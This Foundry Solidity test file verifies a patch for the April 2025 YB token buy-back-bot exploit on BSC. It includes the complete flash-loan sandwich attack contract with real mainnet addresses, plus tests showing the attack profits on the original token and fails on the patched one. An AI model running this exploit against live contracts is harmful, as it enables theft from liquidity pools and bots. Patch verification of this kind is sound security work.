// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// Patch verification for the YB token (BSC, April 2025) buy-back-bot sandwich.
//
// The fix (patch/fix.diff): YB's _tokenTransfer() no longer calls the external buy-back
// bot (bot.swapbuy on every sell, bot.swapsell on every buy). The bot traded at the pair's
// spot price with no slippage bound, from inside the attacker's own transfer, so an
// attacker who first pumps the price makes the bot buy YB back at that price and then
// sells into the BUSD the bot just put in the pair. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/YB.sol) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-04-YBToken_exp --match-path test/YBToken_patch.sol -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPairP {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IV3FlashP {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IRouterP {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

address constant P_V3_POOL = 0x36696169C63e42cd08ce11f5deeBbCeBae652050;
address constant P_PAIR = 0x38231F8Eb79208192054BE60Cb5965e34668350A;
address constant P_BUSD = 0x55d398326f99059fF775485246999027B3197955;
address constant P_YB = 0x04227350eDA8Cb8b1cFb84c727906Cb3CcBff547;
address constant P_BOT = 0x113F16A3341D32c4a38Ca207Ec6ab109cF63e434;
address constant P_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

/// The attack from test/YBToken_exp.sol (AttackerC / AttackerCChild), unchanged apart
/// from the names, so it can run against both versions of YB.
contract YBPatchAttacker {
    uint256 loanAmount = 19200000000000000000000;
    uint256 swapLength = 66;

    function attack() external payable {
        IV3FlashP(P_V3_POOL).flash(address(this), loanAmount, 0, "");
        uint256 balBUSD = IERC20P(P_BUSD).balanceOf(address(this));
        IERC20P(P_BUSD).transfer(msg.sender, balBUSD);
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        for (uint256 i; i < swapLength; i++) {
            YBPatchAttackerChild child = new YBPatchAttackerChild();
            IERC20P(P_BUSD).transfer(P_PAIR, loanAmount / swapLength);
            (uint112 reserve0, uint112 reserve1,) = IPairP(P_PAIR).getReserves();
            uint256 balance1 = IERC20P(P_BUSD).balanceOf(P_PAIR);
            IPairP(P_PAIR).swap(getAmount0ToReachK(balance1, reserve0, reserve1), 0, address(child), "");
            IERC20P(P_YB).transferFrom(address(child), address(this), IERC20P(P_YB).balanceOf(address(child)));
        }

        uint256 balYB = IERC20P(P_YB).balanceOf(address(this));

        for (uint256 i; i < swapLength; i++) {
            IERC20P(P_YB).transfer(P_PAIR, balYB / swapLength);
            (uint112 reserve0, uint112 reserve1,) = IPairP(P_PAIR).getReserves();
            uint256 balance0 = IERC20P(P_YB).balanceOf(P_PAIR);
            IPairP(P_PAIR).swap(0, getAmount1ToReachK(balance0, reserve0, reserve1), address(this), "");
        }

        IERC20P(P_BUSD).transfer(P_V3_POOL, loanAmount + fee0);
    }

    function getAmount0ToReachK(uint256 balance1, uint256 reserve0, uint256 reserve1)
        internal
        pure
        returns (uint256 amount0Out)
    {
        uint256 K = reserve0 * reserve1 * 10000 ** 2;
        uint256 step1 = balance1 * 10000 - (balance1 - reserve1) * 25;
        uint256 step2 = K / step1 / 10000;
        amount0Out = reserve0 - step2 - 1;
    }

    function getAmount1ToReachK(uint256 balance0, uint256 reserve0, uint256 reserve1)
        internal
        pure
        returns (uint256 amount1Out)
    {
        uint256 K = reserve1 * reserve0 * 10000 ** 2;
        uint256 step1 = balance0 * 10000 - (balance0 - reserve0) * 25;
        uint256 step2 = K / step1 / 10000;
        amount1Out = reserve1 - step2 - 1;
    }
}

contract YBPatchAttackerChild {
    constructor() {
        IERC20P(P_YB).approve(msg.sender, type(uint256).max);
    }
}

contract YBTokenPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x04227350eda8cb8b1cfb84c727906cb3ccbff547.hex";
    address attacker = makeAddr("attacker");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 48415276 - 1);
        vm.label(P_YB, "YB");
        vm.label(P_PAIR, "YB/BUSD pair");
        vm.label(P_BOT, "buy-back bot");
        vm.label(P_BUSD, "BUSD");
    }

    function _applyPatch() internal {
        vm.etch(P_YB, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // The PoC's own CREATE address for the attack contract already holds code in the
    // recorded fork state (testPoC() hits CreateCollision), so deploy with CREATE2.
    function _deployAttacker() internal returns (YBPatchAttacker attC) {
        vm.prank(attacker);
        attC = new YBPatchAttacker{salt: keccak256("YBToken_patch")}();
    }

    /// Control: on the original YB the attack nets ~15,261.68 BUSD, paid for by the bot.
    function test_vulnerable_botSandwichedForProfit() public {
        uint256 botBefore = IERC20P(P_BUSD).balanceOf(P_BOT);
        YBPatchAttacker attC = _deployAttacker();
        vm.prank(attacker);
        attC.attack();
        uint256 profit = IERC20P(P_BUSD).balanceOf(attacker);
        uint256 botAfter = IERC20P(P_BUSD).balanceOf(P_BOT);
        emit log_named_decimal_uint("vulnerable: attacker profit (BUSD)", profit, 18);
        emit log_named_decimal_uint("vulnerable: bot BUSD before", botBefore, 18);
        emit log_named_decimal_uint("vulnerable: bot BUSD after", botAfter, 18);
        assertGt(profit, 15_000 ether, "attack should profit on the original YB");
        assertLt(botAfter, botBefore, "the bot pays for it");
    }

    /// Same attack against the patched YB: the bot never trades, the round trip loses
    /// money and the flash loan cannot be repaid, so the whole transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 botBefore = IERC20P(P_BUSD).balanceOf(P_BOT);
        uint256 pairBefore = IERC20P(P_BUSD).balanceOf(P_PAIR);
        YBPatchAttacker attC = _deployAttacker();

        vm.prank(attacker);
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attC.attack();

        assertEq(IERC20P(P_BUSD).balanceOf(attacker), 0, "attacker gains nothing");
        assertEq(IERC20P(P_BUSD).balanceOf(P_BOT), botBefore, "bot keeps its BUSD");
        assertEq(IERC20P(P_BUSD).balanceOf(P_PAIR), pairBefore, "pair keeps its BUSD");
    }

    /// Why it reverts: on the patched token the attack's 66 buys + 66 sells are a plain
    /// round trip that loses BUSD. Run the same callback with the 19,200 BUSD handed over
    /// plus a 10,000 BUSD cushion (so the repayment cannot fail) and measure what is left.
    function test_patched_roundTripLosesMoney() public {
        _applyPatch();
        YBPatchAttacker attC = _deployAttacker();
        uint256 loan = 19200 ether;
        uint256 cushion = 10_000 ether;
        deal(P_BUSD, address(attC), loan + cushion);
        uint256 botBefore = IERC20P(P_BUSD).balanceOf(P_BOT);
        vm.prank(P_V3_POOL);
        attC.pancakeV3FlashCallback(0, 0, ""); // pays the 19,200 BUSD back to the pool
        uint256 left = IERC20P(P_BUSD).balanceOf(address(attC));
        emit log_named_decimal_uint("patched: BUSD lost by the round trip", cushion - left, 18);
        assertLt(left, cushion, "the round trip loses BUSD");
        assertEq(IERC20P(P_BUSD).balanceOf(P_BOT), botBefore, "bot does not trade");
    }

    /// The patched token still trades: an honest buy and sell through the router work,
    /// fees are taken, and the sell-side fund swap still runs; only the bot stays idle.
    function test_patched_routerBuyAndSellStillWork() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(P_BUSD, user, 100 ether);
        uint256 botBefore = IERC20P(P_BUSD).balanceOf(P_BOT);

        address[] memory path = new address[](2);
        vm.startPrank(user);
        IERC20P(P_BUSD).approve(P_ROUTER, type(uint256).max);
        IERC20P(P_YB).approve(P_ROUTER, type(uint256).max);

        path[0] = P_BUSD;
        path[1] = P_YB;
        IRouterP(P_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            60 ether, 0, path, user, block.timestamp
        );
        uint256 ybBought = IERC20P(P_YB).balanceOf(user);
        emit log_named_decimal_uint("patched: YB bought for 60 BUSD", ybBought, 18);
        assertGt(ybBought, 0, "buy works");

        uint256 busdBeforeSell = IERC20P(P_BUSD).balanceOf(user);
        path[0] = P_YB;
        path[1] = P_BUSD;
        IRouterP(P_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            ybBought / 2, 0, path, user, block.timestamp
        );
        vm.stopPrank();
        uint256 busdOut = IERC20P(P_BUSD).balanceOf(user) - busdBeforeSell;
        emit log_named_decimal_uint("patched: BUSD received for selling half", busdOut, 18);
        assertGt(busdOut, 0, "sell works");
        assertEq(IERC20P(P_YB).balanceOf(user), ybBought - ybBought / 2, "sold exactly half");
        assertEq(IERC20P(P_BUSD).balanceOf(P_BOT), botBefore, "bot no longer trades on user transfers");
    }
}
